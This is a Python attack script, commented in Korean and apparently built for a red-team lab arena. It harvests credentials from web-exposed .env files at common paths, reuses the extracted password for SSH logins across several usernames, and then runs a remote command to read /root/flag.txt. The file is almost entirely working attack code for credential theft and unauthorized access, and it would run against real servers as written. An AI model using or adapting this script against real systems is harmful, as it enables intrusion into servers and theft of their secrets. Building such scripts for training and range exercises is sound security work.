"""Path C — 설정 파일 노출 + 비밀번호 재사용 (T1083 + T1552.001 + T1078).

ubuntu-arena:80에서 .env 파일을 읽고, 거기 있는 비밀번호로 SSH 로그인한다.
"""

from __future__ import annotations

import os
import re

import paramiko
import requests

from lib.event_bus import publish

TARGET = os.environ.get("TARGET_HOST", "10.66.10.20")
WEB_PORT = 80
CONFIG_PATHS = ["/.env", "/config/.env", "/backup/.env", "/.env.bak"]


def fetch_config() -> dict:
    for path in CONFIG_PATHS:
        try:
            r = requests.get(f"http://{TARGET}:{WEB_PORT}{path}", timeout=5)
            if r.status_code == 200 and "=" in r.text:
                print(f"[red] config found at {path}")
                creds = {}
                for line in r.text.splitlines():
                    if "=" in line and not line.startswith("#"):
                        k, v = line.split("=", 1)
                        creds[k.strip()] = v.strip().strip("'\"")
                return creds
        except Exception:
            pass
    return {}


def try_ssh(user: str, password: str) -> paramiko.SSHClient | None:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(TARGET, port=22, username=user, password=password, timeout=5)
        return client
    except (paramiko.AuthenticationException, paramiko.SSHException, OSError):
        return None


if __name__ == "__main__":
    publish("red.attempt.started", {"attempt": "C", "path": "initial_access"})
    print("[red] Path C — 설정 파일 노출 + 비밀번호 재사용")

    creds = fetch_config()
    if not creds:
        print("[red] 설정 파일 발견 실패")
        publish("red.done", {"summary": "설정 파일 미발견"})
        raise SystemExit(0)

    password = creds.get("DB_PASSWORD") or creds.get("APP_SECRET") or creds.get("PASSWORD", "")
    users = ["webapp", "deploy", "admin"]
    if "DB_USER" in creds:
        users.insert(0, creds["DB_USER"])

    print(f"[red] extracted password, trying SSH with users: {users}")

    for user in users:
        client = try_ssh(user, password)
        if client:
            print(f"[red] SSH 성공: {user}:{password}")
            publish("red.foothold", {"host": "ubuntu-arena", "user": user, "uid": 1001, "path": "C"})

            _, stdout, _ = client.exec_command("sudo cat /root/flag.txt 2>/dev/null || cat /root/flag.txt 2>/dev/null", timeout=5)
            flag = stdout.read().decode().strip()
            if flag:
                print(f"[red] flag: {flag}")
                publish("red.objective", {"flag": flag})

            client.close()
            break

    publish("red.done", {"summary": "설정 노출 + 재사용 완료"})
